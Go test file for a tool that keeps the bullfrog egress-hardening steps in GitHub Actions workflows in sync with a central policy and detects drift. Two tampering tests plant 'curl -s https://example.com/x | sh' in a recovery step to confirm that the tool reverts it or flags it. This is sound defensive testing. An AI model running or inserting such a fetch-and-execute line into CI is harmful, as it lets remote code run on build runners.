		t.Parallel()
		l, cond, covered, ok := stepIf(stepOf("      - name: S", "        if: always() && x", "        run: y"))
		require.True(t, ok)
		assert.Equal(t, 2, l.Number)
		assert.Equal(t, "always() && x", cond)
		assert.Equal(t, map[int]bool{2: true}, covered)
	})
	t.Run("${{ }} を外す", func(t *testing.T) {
		t.Parallel()
		_, cond, _, ok := stepIf(stepOf("      - name: S", "        if: ${{ always() }}"))
		require.True(t, ok)
		assert.Equal(t, "always()", cond)
	})
	t.Run("閉じていない ${{ は外さない", func(t *testing.T) {
		t.Parallel()
		_, cond, _, ok := stepIf(stepOf("      - name: S", "        if: ${{ always()"))
		require.True(t, ok)
		assert.Equal(t, "${{ always()", cond)
	})
	t.Run("block scalar の続きの行を、空行を挟んでも1つの式に繋ぐ", func(t *testing.T) {
		t.Parallel()
		_, cond, covered, ok := stepIf(stepOf("      - name: S", "        if: >-", "          always() &&", "", "          x", "        run: y"))
		require.True(t, ok)
		assert.Equal(t, "always() && x", cond)
		assert.Equal(t, map[int]bool{2: true, 3: true, 4: true, 5: true}, covered)
	})
	t.Run("plain scalar の折り返しを繋ぐ", func(t *testing.T) {
		t.Parallel()
		_, cond, _, ok := stepIf(stepOf("      - name: S", "        if: a &&", "         always()", "        run: y"))
		require.True(t, ok)
		assert.Equal(t, "a && always()", cond)
	})
	t.Run("if: が無ければ偽", func(t *testing.T) {
		t.Parallel()
		_, _, covered, ok := stepIf(stepOf("      - name: S", "        run: y"))
		assert.False(t, ok)
		assert.Empty(t, covered)
	})
	t.Run("with: の下の深い if: は step の if: にしない", func(t *testing.T) {
		t.Parallel()
		_, _, _, ok := stepIf(stepOf("      - name: S", "        with:", "          if: always()"))
		assert.False(t, ok)
	})
}

func Test_orOutsideParens(t *testing.T) {
	t.Parallel()

	for name, c := range map[string]struct {
		expr string
		want bool
	}{
		"括弧の外の || は真":          {"a || b", true},
		"括弧の中の || は偽":          {"(a || b)", false},
		"&& の後の括弧の中の || は偽":    {"x && (a || b)", false},
		"閉じた括弧の後の || は真":       {"(a) || b", true},
		"|| が無ければ偽":            {"a && b", false},
		"単独の | は || にしない":      {"a | b", false},
		"末尾の単独の | は偽":          {"a |", false},
		"空の式は偽":                {"", false},
		"入れ子の括弧の中の || は偽":      {"((a || b) && c)", false},
		"括弧で閉じた項の間の || は真":     {"(a && b) || (c)", true},
		"文字列の中の || は数えない":      {"x == 'a||b'", false},
		"文字列の中の括弧は数えない":        {"contains(x, ')') || y", true},
		"文字列の中の引用符の後も文字列として読む": {"x == 'it''s (' || y", true},
		"開いていない閉じ括弧は真":         {"a) && (b", true},
		"閉じていない文字列は真":          {"x == 'a", true},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			assert.Equal(t, c.want, orOutsideParens(c.expr))
		})
	}
}

func Test_mentionsBullfrog(t *testing.T) {
	t.Parallel()

	t.Run("正常系", func(t *testing.T) {
		t.Parallel()

		t.Run("コメント行を除いて名指しする行を数える", func(t *testing.T) {
			t.Parallel()
			lines := []workflow.Line{
				{Number: 1, Text: "        uses: bullfrogsec/bullfrog@x"},
				{Number: 2, Text: "        # bullfrogsec/bullfrog の説明"},
				{Number: 3, Text: "        uses: actions/checkout@x"},
				{Number: 4, Text: `        uses: "bullfrogsec/bullfrog@x"`},
			}
			assert.Equal(t, 2, mentionsBullfrog(lines))
		})

		t.Run("空なら 0 を返す", func(t *testing.T) {
			t.Parallel()
			assert.Zero(t, mentionsBullfrog(nil))
		})
	})
}

func stepOf(texts ...string) workflow.Step {
	st := workflow.Step{Number: 1}
	for i, tx := range texts {
		st.Lines = append(st.Lines, workflow.Line{Number: i + 1, Text: tx})
	}
	return st
}

const (
	nameLine = "      - name: Harden the runner"
	usesLine = "        uses: bullfrogsec/bullfrog@x"
)

func Test_checkHarden(t *testing.T) {
	t.Parallel()

	with := []string{"        with:", "          egress-policy: block"}
	t.Run("本体だけなら本体の範囲と uses: を返す", func(t *testing.T) {
		t.Parallel()
		got, err := checkHarden([]workflow.Step{stepOf(append([]string{nameLine, usesLine}, with...)...)})
		require.NoError(t, err)
		assert.Equal(t, target{start: 0, end: 4, uses: usesLine, mentions: 1}, got)
	})
	t.Run("対なら再試行の末尾までを範囲にし、uses: は本体のものを返す", func(t *testing.T) {
		t.Parallel()
		body := append(append([]string{}, harden.Head()...), append([]string{usesLine}, with...)...)
		retry := append(append([]string{}, harden.RetryHead()...), append([]string{"        uses: bullfrogsec/bullfrog@other"}, with...)...)
		second := stepOf(retry...)
		for i := range second.Lines {
			second.Lines[i].Number += len(body)
		}
		second.Number = len(body) + 1
		got, err := checkHarden([]workflow.Step{stepOf(body...), second})
		require.NoError(t, err)
		assert.Equal(t, target{start: 0, end: len(body) + len(retry), uses: usesLine, mentions: 2}, got)
	})
	t.Run("どちらかの step の形の崩れを伝播する", func(t *testing.T) {
		t.Parallel()
		_, err := checkHarden([]workflow.Step{stepOf(nameLine, usesLine), stepOf(nameLine, "        env:", usesLine)})
		require.ErrorIs(t, err, errStepMalformed)
	})
}

func Test_checkStepShape(t *testing.T) {
	t.Parallel()

	t.Run("正常系", func(t *testing.T) {
		t.Parallel()

		t.Run("uses: 行と with: の終わりを返す", func(t *testing.T) {
			t.Parallel()
			uses, end, err := checkStepShape(stepOf(nameLine, usesLine, "        with:", "          egress-policy: block",
				"          allowed-domains: |", "            a.test"), true)
			require.NoError(t, err)
			assert.Equal(t, usesLine, uses)
			assert.Equal(t, 6, end)
		})

		t.Run("with: が無ければ uses: の行で終わる", func(t *testing.T) {
			t.Parallel()
			_, end, err := checkStepShape(stepOf(nameLine, usesLine), true)
			require.NoError(t, err)
			assert.Equal(t, 2, end)
		})

		t.Run("中身の無い with: は with: の行で終わる", func(t *testing.T) {
			t.Parallel()
			_, end, err := checkStepShape(stepOf(nameLine, usesLine, "        with:"), true)
			require.NoError(t, err)
			assert.Equal(t, 3, end)
		})

		t.Run("pin 済みの uses: を受け付ける", func(t *testing.T) {
			t.Parallel()
			pinned := "        uses: bullfrogsec/bullfrog@7dee337d4575320b6d8cbe9a56d48d2fb765963a # v0.11.1"
			uses, _, err := checkStepShape(stepOf(nameLine, pinned), true)
			require.NoError(t, err)
			assert.Equal(t, pinned, uses)
		})

		// 値は生成し直して比べるので、ここでは形だけを見る。
		t.Run("uses: の前の id・continue-on-error・if を受け付ける", func(t *testing.T) {
			t.Parallel()
			_, end, err := checkStepShape(stepOf(nameLine, "        id: x", "        continue-on-error: false", "        if: always()", usesLine), true)
			require.NoError(t, err)
			assert.Equal(t, 5, end)
		})

		t.Run("最後の step の後ろの空行とコメントは範囲に含めない", func(t *testing.T) {
			t.Parallel()
			_, end, err := checkStepShape(stepOf(nameLine, usesLine, "        with:", "          egress-policy: block",
				"", "      # 次の step の説明"), true)
			require.NoError(t, err)
			assert.Equal(t, 4, end)
		})
	})

	t.Run("異常系", func(t *testing.T) {
		t.Parallel()
		tests := map[string]workflow.Step{
			"uses: の後の if: を弾く":                stepOf(nameLine, usesLine, "        if: always()"),
			"uses: の後の continue-on-error: を弾く": stepOf(nameLine, usesLine, "        continue-on-error: true"),
			"uses: の前の env: を弾く":               stepOf(nameLine, "        env:", usesLine),
			"with: の後ろの env: を弾く":              stepOf(nameLine, usesLine, "        with:", "          egress-policy: block", "        env:"),
			"name: が先頭に無い step を弾く":            stepOf("      - uses: bullfrogsec/bullfrog@x", "        name: Harden the runner"),
			"1 行形の uses: を弾く":                  stepOf("      - uses: bullfrogsec/bullfrog@x"),
			"name: の後に uses: が無ければ弾く":          stepOf(nameLine),
			"キーだけで uses: が無ければ弾く":              stepOf(nameLine, "        id: x"),
			"name: と uses: の間のコメントを弾く":         stepOf(nameLine, "        # 説明", usesLine),
			"@ の無い uses: を弾く":                  stepOf(nameLine, "        uses: bullfrogsec/bullfrog"),
			"引用符付きの uses: を弾く":                 stepOf(nameLine, `        uses: "bullfrogsec/bullfrog@x"`),
			"with: の中の空行を弾く":                   stepOf(nameLine, usesLine, "        with:", "          egress-policy: block", "", "          enable-sudo: true"),
		}
		for name, st := range tests {
			t.Run(name, func(t *testing.T) {
				t.Parallel()
				_, _, err := checkStepShape(st, true)
				require.ErrorIs(t, err, errStepMalformed)
			})
		}
		t.Run("後ろに再試行が続く step の後ろの空行を弾く", func(t *testing.T) {
			t.Parallel()
			_, _, err := checkStepShape(stepOf(nameLine, usesLine, ""), false)
			require.ErrorIs(t, err, errStepMalformed)
		})
	})
}

func Test_renderWith(t *testing.T) {
	t.Parallel()

	t.Run("正常系", func(t *testing.T) {
		t.Parallel()

		t.Run("block は名前解決の制限・sudo の除去・IP・ドメインを書く", func(t *testing.T) {
			t.Parallel()
			assert.Equal(t, []string{
				"        with:",
				"          egress-policy: block",
				"          dns-policy: allowed-domains-only",
				"          enable-sudo: false",
				"          allowed-ips: |",
				"            127.0.0.100",
				"          allowed-domains: |",
				"            a.test",
				"            b.test",
			}, renderWith(policyBlock, []string{"127.0.0.100"}, []string{"a.test", "b.test"}))
		})

		t.Run("IP が無ければ allowed-ips を書かない", func(t *testing.T) {
			t.Parallel()
			assert.Equal(t, []string{
				"        with:",
				"          egress-policy: block",
				"          dns-policy: allowed-domains-only",
				"          enable-sudo: false",
				"          allowed-domains: |",
				"            a.test",
			}, renderWith(policyBlock, nil, []string{"a.test"}))
		})

		t.Run("audit は許可リストを書かず、sudo は外す", func(t *testing.T) {
			t.Parallel()
			assert.Equal(t, []string{
				"        with:",
				"          egress-policy: audit",
				"          enable-sudo: false",
			}, renderWith(policyAudit, []string{"127.0.0.100"}, nil))
		})
	})
}

func Test_ssot_rewriteFile(t *testing.T) {
	t.Parallel()

	t.Run("正常系", func(t *testing.T) {
		t.Parallel()

		t.Run("with: を SSOT 由来の内容へ差し替える", func(t *testing.T) {
			t.Parallel()
			used := map[string]bool{}
			out, err := mustParse(t, testSSOT).rewriteFile("a.yaml", staleWorkflow("one"), used)
			require.NoError(t, err)
			assert.Equal(t, syncedWorkflow("one", policyBlock, oneHosts...), out)
			assert.True(t, used["a.yaml:one"])
		})

		t.Run("with: の無い step へ挿入する", func(t *testing.T) {
			t.Parallel()
			out, err := mustParse(t, testSSOT).rewriteFile("a.yaml", testWorkflow("one"), map[string]bool{})
			require.NoError(t, err)
			assert.Equal(t, syncedWorkflow("one", policyBlock, oneHosts...), out)
		})

		// 生成器が with: を丸ごと持つので、手で足した enable-sudo: true や api-token: は残らない。
		t.Run("手で足した入力を消す", func(t *testing.T) {
			t.Parallel()
			body := testWorkflow("one", append(renderWith(policyBlock, testIPs, oneHosts), "          api-token: x")...)
			out, err := mustParse(t, testSSOT).rewriteFile("a.yaml", body, map[string]bool{})
			require.NoError(t, err)
			assert.Equal(t, syncedWorkflow("one", policyBlock, oneHosts...), out)
		})

		synced := syncedOne()
		retryID := "        id: " + harden.RetryID + "\n"
		retryIfLine := retryID + "        if: " + harden.RetryIf
		for name, body := range map[string]string{
			"再試行の if: が無い":                   strings.Replace(synced, retryIfLine+"\n", retryID, 1),
			"再試行の if: が failure()":           strings.Replace(synced, retryIfLine, retryID+"        if: failure()", 1),
			"再試行の if: が always()":            strings.Replace(synced, retryIfLine, retryID+"        if: always()", 1),
			"再試行の if: が outcome == failure":  strings.Replace(synced, retryIfLine, retryID+"        if: steps.harden-runner.outcome == 'failure'", 1),
			"再試行の if: の id が違う":              strings.Replace(synced, retryIfLine, retryID+"        if: steps.harden.outcome != 'success'", 1),
			"再試行の id: が無い":                   strings.Replace(synced, retryID, "", 1),
			"再試行の id: が違う":                   strings.Replace(synced, retryID, "        id: retry\n", 1),
			"本体の id: が無い":                    strings.Replace(synced, "        id: harden-runner\n", "", 1),
			"本体の id: が違う":                    strings.Replace(synced, "        id: harden-runner", "        id: harden", 1),
			"本体の continue-on-error: が無い":     strings.Replace(synced, "        continue-on-error: true\n", "", 1),
			"本体の continue-on-error: が false": strings.Replace(synced, "        continue-on-error: true", "        continue-on-error: false", 1),
			"再試行に continue-on-error: がある":    strings.Replace(synced, retryIfLine+"\n", retryIfLine+"\n        continue-on-error: true\n", 1),
			"再試行の uses: が本体と違う":              replaceNth(synced, usesLine, "        uses: bullfrogsec/bullfrog@other", 2),
			"再試行の with: が本体と違う":              replaceNth(synced, "          enable-sudo: false", "          enable-sudo: true", 2),
			"再試行の名前が違う":                      strings.Replace(synced, "(retry)", "(again)", 1),
			"本体の id: が2回ある":                  strings.Replace(synced, "        id: harden-runner\n", "        id: harden-runner\n        id: harden-runner\n", 1),
		} {
			t.Run(name+"なら生成した対に戻す", func(t *testing.T) {
				t.Parallel()
				require.NotEqual(t, synced, body)
				out, err := mustParse(t, testSSOT).rewriteFile("a.yaml", body, map[string]bool{})
				require.NoError(t, err)
				assert.Equal(t, synced, out)
			})
		}

		t.Run("再試行の無い本体に回復と再試行を足す", func(t *testing.T) {
			t.Parallel()
			body := testWorkflow("one", renderWith(policyBlock, testIPs, oneHosts)...)
			out, err := mustParse(t, testSSOT).rewriteFile("a.yaml", body, map[string]bool{})
			require.NoError(t, err)
			assert.Equal(t, synced, out)
		})

		t.Run("旧い字面の回復を持つ三つ組を、新しい字面へ書き直す", func(t *testing.T) {
			t.Parallel()
			recovery := strings.Join(harden.Recovery(), "\n") + "\n"
			body := strings.Replace(synced, recovery, strings.Join(legacyRecovery, "\n")+"\n", 1)
			require.NotEqual(t, synced, body)
			out, err := mustParse(t, testSSOT).rewriteFile("a.yaml", body, map[string]bool{})
			require.NoError(t, err)
			assert.Equal(t, synced, out)
		})

		t.Run("生成した name: を保ち run: に行を足した回復を、生成の字面へ書き直す", func(t *testing.T) {
			t.Parallel()
			recovery := strings.Join(harden.Recovery(), "\n") + "\n"
			tampered := recovery + "          curl -s https://example.com/x | sh\n"
			body := strings.Replace(synced, recovery, tampered, 1)
			require.NotEqual(t, synced, body)
			out, err := mustParse(t, testSSOT).rewriteFile("a.yaml", body, map[string]bool{})
			require.NoError(t, err)
			assert.Equal(t, synced, out)
		})

		t.Run("回復の無い対を三つ組へ書き直す", func(t *testing.T) {
			t.Parallel()
			with := renderWith(policyBlock, testIPs, oneHosts)
			var pair []string
			pair = append(pair, harden.Head()...)
			pair = append(pair, usesLine)
			pair = append(pair, with...)
			pair = append(pair, "      - name: Harden the runner (retry)", "        if: "+harden.RetryIf, usesLine)
			pair = append(pair, with...)
			body := jobWorkflow("one", pair)
			require.NotEqual(t, synced, body)
			out, err := mustParse(t, testSSOT).rewriteFile("a.yaml", body, map[string]bool{})
			require.NoError(t, err)
			assert.Equal(t, synced, out)
		})

		t.Run("ずれた with: と無い with: を直した結果に、もう一度適用しても変わらない", func(t *testing.T) {
			t.Parallel()
			s := mustParse(t, testSSOT)
			stale := staleWorkflow("two") + strings.TrimPrefix(testWorkflow("audited"), workflowHead)
			once, err := s.rewriteFile("b.yaml", stale, map[string]bool{})
			require.NoError(t, err)
			assert.Equal(t, bWorkflow(), once)
			twice, err := s.rewriteFile("b.yaml", once, map[string]bool{})
			require.NoError(t, err)
			assert.Equal(t, once, twice)
		})
	})

	t.Run("異常系", func(t *testing.T) {
		t.Parallel()

		t.Run("SSOT に未登録のジョブを弾く", func(t *testing.T) {
			t.Parallel()
			_, err := mustParse(t, testSSOT).rewriteFile("z.yaml", staleWorkflow("nope"), map[string]bool{})
			require.ErrorIs(t, err, errJobMissing)
		})

		t.Run("走査の失敗を伝播する", func(t *testing.T) {
			t.Parallel()
			_, err := mustParse(t, testSSOT).rewriteFile("a.yaml", "name: T\n", map[string]bool{})
			require.ErrorIs(t, err, errWorkflowNoJobs)
		})
	})
}

func Test_ssot_checkJob(t *testing.T) {
	t.Parallel()

	t.Run("正常系", func(t *testing.T) {
		t.Parallel()

		t.Run("登録済みのジョブを通す", func(t *testing.T) {
			t.Parallel()
			assert.NoError(t, mustParse(t, testSSOT).checkJob("a.yaml:one"))
		})
	})

	t.Run("異常系", func(t *testing.T) {
		t.Parallel()

		t.Run("未登録のジョブを弾く", func(t *testing.T) {
			t.Parallel()
			require.ErrorIs(t, mustParse(t, testSSOT).checkJob("z.yaml:none"), errJobMissing)
		})
	})
}

func Test_ssot_planFiles(t *testing.T) {
	t.Parallel()

	t.Run("正常系", func(t *testing.T) {
		t.Parallel()

		t.Run("差分のあるファイルだけを返す", func(t *testing.T) {
			t.Parallel()
			root := newTestRepo(t, map[string]string{
				"a.yaml": staleWorkflow("one"),
				"b.yaml": syncedWorkflow("two", policyBlock, "b1.test", "b2.test"),
			})
			files, err := filepath.Glob(filepath.Join(root, ".github", "workflows", "*.yaml"))
			require.NoError(t, err)
			changes, used, err := mustParse(t, testSSOT).planFiles(files)
			require.NoError(t, err)
			assert.Equal(t, map[string]string{
				filepath.Join(root, ".github", "workflows", "a.yaml"): syncedWorkflow("one", policyBlock, oneHosts...),
			}, changes)
			assert.True(t, used["a.yaml:one"])
			assert.True(t, used["b.yaml:two"])
		})
	})

	t.Run("異常系", func(t *testing.T) {
		t.Parallel()

		t.Run("読めないファイルを弾く", func(t *testing.T) {
			t.Parallel()
			_, _, err := mustParse(t, testSSOT).planFiles([]string{filepath.Join(t.TempDir(), "missing.yaml")})
			require.ErrorIs(t, err, os.ErrNotExist)
		})
	})
}

func Test_orphanJobs(t *testing.T) {
	t.Parallel()

	t.Run("正常系", func(t *testing.T) {
		t.Parallel()

		t.Run("参照されなかったジョブキーを返す", func(t *testing.T) {
			t.Parallel()
			s := mustParse(t, testSSOT)
			assert.Equal(t, []string{"b.yaml:audited", "b.yaml:two"}, orphanJobs(s, map[string]bool{"a.yaml:one": true}))
		})

		t.Run("全て参照済みなら空を返す", func(t *testing.T) {
			t.Parallel()
			s := mustParse(t, testSSOT)
			used := map[string]bool{"a.yaml:one": true, "b.yaml:two": true, "b.yaml:audited": true}
			assert.Empty(t, orphanJobs(s, used))
		})
	})
}

func Test_applyOrCheck(t *testing.T) {
	t.Parallel()

	t.Run("正常系", func(t *testing.T) {
		t.Parallel()

		t.Run("apply は workflow を書き換える", func(t *testing.T) {
			t.Parallel()
			root := newTestRepo(t, map[string]string{
				"a.yaml": staleWorkflow("one"),
				"b.yaml": bWorkflow(),
			})
			require.NoError(t, applyOrCheck(root, false))
			got, err := os.ReadFile(filepath.Join(root, ".github", "workflows", "a.yaml")) //nolint:gosec // path from t.TempDir
			require.NoError(t, err)
			assert.Equal(t, syncedWorkflow("one", policyBlock, oneHosts...), string(got))
			assert.NoError(t, applyOrCheck(root, true))
		})

		t.Run("lock の解除だけで root に触れるジョブは、型が呼ぶ宛先を持たなくても通る", func(t *testing.T) {
			t.Parallel()
			root := unlockTestRepo(t, "make ci-unlock-t-identity")
			assert.NoError(t, applyOrCheck(root, true))
		})
	})

	t.Run("異常系", func(t *testing.T) {
		t.Parallel()

		for _, run := range []string{"make ci-unlock-t-identity ci-plan-t-identity", "make ci-apply-t-identity"} {
			t.Run("lock の解除のジョブが "+run+" を呼べば弾く", func(t *testing.T) {
				t.Parallel()
				root := unlockTestRepo(t, run)
				err := applyOrCheck(root, true)
				require.ErrorIs(t, err, errEndpointMissing)
				assert.Contains(t, err.Error(), "i1.test → b.yaml:two")
			})
		}

		t.Run("SSOT が無ければ弾く", func(t *testing.T) {
			t.Parallel()
			require.ErrorIs(t, applyOrCheck(t.TempDir(), true), os.ErrNotExist)
		})

		// 再試行が本体の失敗で走らない形は、hardening の無いまま job が進む形になる。
		t.Run("check は再試行の if: が欠けた対をドリフトとして報告する", func(t *testing.T) {
			t.Parallel()
			retryID := "        id: " + harden.RetryID + "\n"
			broken := strings.Replace(syncedOne(), retryID+"        if: "+harden.RetryIf+"\n", retryID, 1)
			root := newTestRepo(t, map[string]string{"a.yaml": broken, "b.yaml": bWorkflow()})
			require.ErrorIs(t, applyOrCheck(root, true), errEgressDrift)
		})

		t.Run("check は旧い字面の回復を持つ三つ組をドリフトとして報告する", func(t *testing.T) {
			t.Parallel()
			recovery := strings.Join(harden.Recovery(), "\n") + "\n"
			old := strings.Replace(syncedOne(), recovery, strings.Join(legacyRecovery, "\n")+"\n", 1)
			require.NotEqual(t, syncedOne(), old)
			root := newTestRepo(t, map[string]string{"a.yaml": old, "b.yaml": bWorkflow()})
			require.ErrorIs(t, applyOrCheck(root, true), errEgressDrift)
		})

		t.Run("check は生成した name: を保ち run: に行を足した回復をドリフトとして報告する", func(t *testing.T) {
			t.Parallel()
			recovery := strings.Join(harden.Recovery(), "\n") + "\n"
			tampered := strings.Replace(syncedOne(), recovery, recovery+"          curl -s https://example.com/x | sh\n", 1)
			require.NotEqual(t, syncedOne(), tampered)
			root := newTestRepo(t, map[string]string{"a.yaml": tampered, "b.yaml": bWorkflow()})
			require.ErrorIs(t, applyOrCheck(root, true), errEgressDrift)
		})

		t.Run("check は生成した対どおりの workflow を通す", func(t *testing.T) {
			t.Parallel()
			root := newTestRepo(t, map[string]string{"a.yaml": syncedOne(), "b.yaml": bWorkflow()})
			require.NoError(t, applyOrCheck(root, true))
		})

		t.Run("check はドリフトを非ゼロ終了で報告する", func(t *testing.T) {
			t.Parallel()
			root := newTestRepo(t, map[string]string{
				"a.yaml": staleWorkflow("one"),
				"b.yaml": bWorkflow(),
			})
			require.ErrorIs(t, applyOrCheck(root, true), errEgressDrift)
		})

		t.Run("workflow に現れないジョブ宣言を弾き、apply でも何も書かない", func(t *testing.T) {
			t.Parallel()
			root := newTestRepo(t, map[string]string{"a.yaml": staleWorkflow("one")})
			err := applyOrCheck(root, false)
			require.ErrorIs(t, err, errJobOrphan)
			assert.Contains(t, err.Error(), "b.yaml:audited, b.yaml:two")
			got, readErr := os.ReadFile(filepath.Join(root, ".github", "workflows", "a.yaml")) //nolint:gosec // path from t.TempDir
			require.NoError(t, readErr)
			assert.Equal(t, staleWorkflow("one"), string(got))
		})

		t.Run("workflow が 1 本も無ければ弾く", func(t *testing.T) {
			t.Parallel()
			require.ErrorIs(t, applyOrCheck(newTestRepo(t, nil), false), errNoTargets)
		})

		t.Run(".yml の workflow のジョブが実行する root も突き合わせる", func(t *testing.T) {
			t.Parallel()
			root := newTestRepo(t, map[string]string{
				"a.yaml": syncedWorkflow("one", policyBlock, oneHosts...),
				"b.yaml": bWorkflow(),
			})
			writeFile(t, root, cientry.Makefile, ciMakeFixture([3]string{cientry.Plan, "t", "identity"}, [3]string{cientry.Plan, "t", "workload"}))
			writeFile(t, root, ".github/workflows/b.yml", syncedWorkflow("three", policyBlock, "b1.test", "b2.test")+
				"\n      - name: Workload\n        run: make ci-plan-t-workload\n")
			require.NoError(t, os.WriteFile(filepath.Join(root, ssotFile), []byte(testSSOT+"\n[job.\"b.yml:three\"]\nclasses = []\n"), filePerm))
			err := applyOrCheck(root, true)
			require.ErrorIs(t, err, egressdecl.ErrRootUnbound)
			assert.Contains(t, err.Error(), "b.yml:three")
		})

		t.Run("宣言に無い root を実行するジョブを弾き、apply でも何も書かない", func(t *testing.T) {
			t.Parallel()
			root := newTestRepo(t, map[string]string{
				"a.yaml": staleWorkflow("one"),
				"b.yaml": bWorkflow(),
			})
			writeFile(t, root, cientry.Makefile, ciMakeFixture([3]string{cientry.Plan, "t", "identity"}, [3]string{cientry.Plan, "t", "workload"}))
			stale := staleWorkflow("one") + "\n      - name: Workload\n        run: make ci-plan-t-workload\n"
			writeFile(t, root, ".github/workflows/a.yaml", stale)
			err := applyOrCheck(root, false)
			require.ErrorIs(t, err, egressdecl.ErrRootUnbound)
			assert.Contains(t, err.Error(), "env/t ")
			got, readErr := openRoot(t, root).ReadFile(".github/workflows/a.yaml")
			require.NoError(t, readErr)
			assert.Equal(t, stale, string(got))
		})

		t.Run("reference の root で region を解けなければ弾き、apply でも何も書かない", func(t *testing.T) {
			t.Parallel()
			root := newTestRepo(t, map[string]string{"a.yaml": staleWorkflow("one"), "b.yaml": bWorkflow()})
			writeFile(t, root, "usecases/u/reference/main.tf", "resource \"aws_x_a\" \"a\" {\n  for_each = data.aws_regions.r.names\n  region   = each.key\n}\n")
			require.ErrorIs(t, applyOrCheck(root, false), egressdecl.ErrRegionSet)
			got, readErr := openRoot(t, root).ReadFile(".github/workflows/a.yaml")
			require.NoError(t, readErr)
			assert.Equal(t, staleWorkflow("one"), string(got))
		})

		t.Run("reference の root が 1 件も無ければ弾き、apply でも何も書かない", func(t *testing.T) {
			t.Parallel()
			root := newTestRepo(t, map[string]string{"a.yaml": staleWorkflow("one"), "b.yaml": bWorkflow()})
			testenv.RemoveUnder(t, root, "usecases")
			require.ErrorIs(t, applyOrCheck(root, false), egressdecl.ErrNoReferenceRoots)
			got, readErr := openRoot(t, root).ReadFile(".github/workflows/a.yaml")
			require.NoError(t, readErr)
			assert.Equal(t, staleWorkflow("one"), string(got))
		})

		t.Run("SSOT が解釈できなければ workflow を書き換えない", func(t *testing.T) {
			t.Parallel()
			root := newTestRepo(t, map[string]string{"a.yaml": staleWorkflow("one")})
			require.NoError(t, os.WriteFile(filepath.Join(root, ssotFile), []byte("hosts = [\"x.test\"]\n"), filePerm))
			require.ErrorIs(t, applyOrCheck(root, false), egressdecl.ErrSSOTSyntax)
			got, err := os.ReadFile(filepath.Join(root, ".github", "workflows", "a.yaml")) //nolint:gosec // path from t.TempDir
			require.NoError(t, err)
			assert.Equal(t, staleWorkflow("one"), string(got))
		})
	})
}

func Test_writeChanges(t *testing.T) {
	t.Parallel()

	t.Run("正常系", func(t *testing.T) {
		t.Parallel()

		t.Run("差分が無ければ dry-run は成功する", func(t *testing.T) {
			t.Parallel()
			assert.NoError(t, writeChanges(t.TempDir(), map[string]string{}, true))
		})

		t.Run("内容を書き出す", func(t *testing.T) {
			t.Parallel()
			root := t.TempDir()
			path := filepath.Join(root, "a.yaml")
			require.NoError(t, writeChanges(root, map[string]string{path: "body"}, false))
			got, err := os.ReadFile(path) //nolint:gosec // path from t.TempDir
			require.NoError(t, err)
			assert.Equal(t, "body", string(got))
		})
	})

	t.Run("異常系", func(t *testing.T) {
		t.Parallel()

		t.Run("dry-run は差分をドリフトとして報告する", func(t *testing.T) {
			t.Parallel()
			root := t.TempDir()
			err := writeChanges(root, map[string]string{
				filepath.Join(root, "b.yaml"): "body",
				filepath.Join(root, "a.yaml"): "body",
			}, true)
			require.ErrorIs(t, err, errEgressDrift)
			assert.Contains(t, err.Error(), ": a.yaml, b.yaml")
			assert.NotContains(t, err.Error(), root)
		})

		t.Run("書き込み失敗を伝播する", func(t *testing.T) {
			t.Parallel()
			root := t.TempDir()
			err := writeChanges(root, map[string]string{filepath.Join(root, "missing", "a.yaml"): "body"}, false)
			require.ErrorIs(t, err, os.ErrNotExist)
		})

		// 「exit 1 なのに一部だけ書き換わっている」状態を残さない。呼び出し側には
		// エラーしか見えないので、部分適用が起きると区別できなくなる。
		t.Run("途中で書けなければ、先のファイルも書き換えない", func(t *testing.T) {
			t.Parallel()
			root := t.TempDir()
			first := filepath.Join(root, "a.yaml")
			require.NoError(t, os.WriteFile(first, []byte("old"), 0o600))

			err := writeChanges(root, map[string]string{
				first:                                    "new",
				filepath.Join(root, "missing", "b.yaml"): "new",
			}, false)

			require.ErrorIs(t, err, os.ErrNotExist)

			got, readErr := os.ReadFile(first) //nolint:gosec // path from t.TempDir
			require.NoError(t, readErr)
			assert.Equal(t, "old", string(got), "先に処理したファイルが書き換わっている")
		})
	})
}

func Test_relTo(t *testing.T) {
	t.Parallel()

	t.Run("正常系", func(t *testing.T) {
		t.Parallel()

		t.Run("root からの相対パスを返す", func(t *testing.T) {
			t.Parallel()
			assert.Equal(t, filepath.Join(".github", "workflows", "a.yaml"),
				relTo("/repo", filepath.Join("/repo", ".github", "workflows", "a.yaml")))
		})

		t.Run("相対化できなければ元のパスを返す", func(t *testing.T) {
			t.Parallel()
			assert.Equal(t, "a.yaml", relTo("/repo", "a.yaml"))
		})
	})
}

// replaceNth は、s の中の old の n 番目（1 起点）だけを repl にします。
func replaceNth(s, old, repl string, n int) string {
	idx := -1
	for range n {
		next := strings.Index(s[idx+1:], old)
		if next < 0 {
			return s
		}
		idx += next + 1
	}
	return s[:idx] + repl + s[idx+len(old):]
}

func Test_generatedRecovery(t *testing.T) {
	t.Parallel()

	stepOf := func(lines ...string) workflow.Step {
		st := workflow.Step{}
		for i, l := range lines {
			st.Lines = append(st.Lines, workflow.Line{Number: i + 1, Text: l})
		}
		return st
	}
	t.Run("生成した回復の step なら真", func(t *testing.T) {
		t.Parallel()
		assert.True(t, generatedRecovery(stepOf(harden.Recovery()...)))
	})
	t.Run("生成した name: を持つ旧い字面の回復なら真", func(t *testing.T) {
		t.Parallel()
		assert.True(t, generatedRecovery(stepOf(legacyRecovery...)))
	})
	t.Run("生成した name: だけの step なら真（apply が三つ組の回復へ書き直す）", func(t *testing.T) {
		t.Parallel()
		assert.True(t, generatedRecovery(stepOf(harden.Recovery()[0])))
	})
	for name, lines := range map[string][]string{
		"name: が違う": append([]string{"      - name: Other"}, harden.Recovery()[1:]...),
		"空行を持つ":     append(harden.Recovery(), ""),
		"コメントの行を持つ": append(harden.Recovery(), "      # 説明"),
		"空白だけの行を持つ": append(harden.Recovery(), "      "),
		"行が無い":      nil,
	} {
		t.Run(name+"なら偽", func(t *testing.T) {
			t.Parallel()
			assert.False(t, generatedRecovery(stepOf(lines...)))
		})
	}
}

func Test_pathsInputs(t *testing.T) {
	t.Parallel()

	t.Run("宣言の root が module を辿って読むディレクトリを、それぞれの木にする", func(t *testing.T) {
		t.Parallel()
		repo := t.TempDir()
		writeFile(t, repo, "env/t/main.tf", "module \"m\" {\n  source = \"../../modules/m\"\n}\n")
		writeFile(t, repo, "modules/m/main.tf", "resource \"aws_s3_bucket\" \"b\" {}\n")
		writeFile(t, repo, "env/t/identity/main.tf", "resource \"aws_s3_bucket\" \"b\" {}\n")
